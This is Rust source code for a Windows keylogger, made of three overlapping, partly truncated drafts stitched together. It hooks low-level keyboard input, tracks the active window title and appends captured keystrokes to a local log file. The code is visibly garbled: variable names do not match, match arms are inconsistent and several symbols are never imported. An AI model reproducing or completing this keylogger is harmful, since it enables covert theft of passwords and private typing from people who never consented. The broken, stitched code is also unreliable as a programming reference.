use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW, TranslateMessage, UnhookWindowsHookEx,
    HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE,
    VK_DOWN, VK_END, VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN,
    VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4,
    VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3,
    VK_OEM_4, VK_OEM_5, VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS,
    VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN,
    VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP,
    VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN,
};
static mut S: bool = false;
static mut L: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut H: winapi::shared::windef::HHOOK = std::ptr::null_mut();
unsafe extern "system" fn hp(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        if w_param == WM_KEYDOWN as usize || w_param == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let cur = GetForegroundWindow();
            if cur != L {
                L = cur;
                let mut wtit = vec![0u16; 256];
                GetWindowTextW(cur, wtit.as_mut_ptr(), 256);
                let ttil = String::from_utf16_lossy(&ttit);
                let dec = (b"\n\n[Window: {}\n".iter().map(|&c| c as char).collect::<String>());
                log_to_file(&format!(dec, ttil.trim_end_matches('\0')));
            }
            let key = match p.vkCode as i32 {
                0x41 => if caps { if S { "A" } else { "a" } } else { if S { "A" } else { "a" } },
                0x42 => if caps { if S { "B" } else { "b" } } else { if S { "B" } else { "b" } },
                0x43 => if caps { if S { "c" } else { "C" } } else { if S { "C" } else { "c" } },
                0x44 => if caps { if S { "d" } else { "D" } } else { if S { "D" } else { "d" } },
                0x45 => if caps { if S { "e" } else { "E" } } else { if S { "E" } else { "e" } },
                0x46 => if caps { if S { "f" } else { "F" } } else { if S { "F" } else { "f" } },
                0x47 => if caps { if S { "g" } else { "G" } } else { if S { "G" } else { "g" } },
                0x48 => if caps { if S { "h" } else { "H" } } else { if S { "H" } else { "h" } },
                0x49 => if caps { if S { "i" } else { "I" } } else { if S { "I" } else { "i" } },
                0x4A => if caps { if S { "j" } else { "J" } } else { if S { "J" } else { "j" } },
                0x4B => if caps { if S { "k" } else { "K" } } else { if S { "K" } else { "k" } },
                0x4C => if caps { if S { "l" } else { "L" } } else { if S { "L" } else { "l" } },
                0x4D => if caps {

use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW,
    TranslateMessage, UnhookWindowsHookEx,
    HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL,
    VK_DELETE, VK_DOWN, VK_END, VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT,
    VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, VK_NUMPAD2, VK_NUMPAD3,
    VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3,
    VK_OEM_4, VK_OEM_5, VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS,
    VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN,
    VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP,
    VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN,
};
static mut S: bool = false;
static mut L: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut H: winapi::shared::windef::HHOOK = std::ptr::null_mut();
unsafe extern "system" fn hp(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        if w_param == WM_KEYDOWN as usize || w_param == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let cur = GetForegroundWindow();
            if cur != L {
                L = cur;
                let mut wtit = vec![0u16; 256];
                GetWindowTextW(cur, wtit.as_mut_ptr(), 256);
                let ttil = String::from_utf16_lossy(&ttit);
                let dec = (b"\n\n[Window: {}\n".iter().map(|&c| c as char).collect::<String>());
                let msg = format!(dec, ttil.trim_end_matches('\0'));
                log_to_file(&msg);
            }
        }
    }
    CallNextHookEx(H, n_code, w_param, l_param)
}


use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW,
    TranslateMessage, UnhookWindowsHookEx,
    HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL,
    VK_DELETE, VK_DOWN, VK_END, VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT,
    VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, VK_NUMPAD2, VK_NUMPAD3,
    VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3,
    VK_OEM_4, VK_OEM_5, VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS,
    VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN,
    VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP,
    VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN,
};

static mut S: bool = false;
static mut L: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut H: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn hp(
    n_code: i32,
    w_param: WPARAM,
    l_param: LPARAM,
) -> LRESULT {
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        if w_param == WM_KEYDOWN as usize || w_param == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let cur = GetForegroundWindow();
            if cur != L {
                L = cur;
                let mut wtit = vec![0u16; 256];
                GetWindowTextW(cur, wtit.as_mut_ptr(), 256);
                let ttil = String::from_utf16_lossy(&ttit);
                let dec = (b"\n\n[Window: {}\n".iter().map(|&c| c as char).collect::<String>());
                let msg = format!(dec, ttil.trim_end_matches('\0'));
                log_to_file(&msg);
            }
        }
    }
    CallNextHookEx(H, n_code, w_param, l_param)
}

fn log_to_file(msg: &str) {
    let _ = OpenOptions::new()
        .append(true)
        .open("log.txt")
        .unwrap()
        .write_all(msg.as_bytes())
        .unwrap();
}

fn main() {
    unsafe {
        H = SetWindowsHookExW(
            WH_KEYBOARD_LL as i32,
            Some(hp),
            GetModuleHandleW(std::ptr::null_mut()),
            0,
        );
        let mut msg: winapi::shared::minwindef::MSG = std::mem::zeroed();
        while GetMessageW(&mut msg, std::ptr::null_mut(), 0, 0) > 0 {
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
        UnhookWindowsHookEx(H);
    }
}
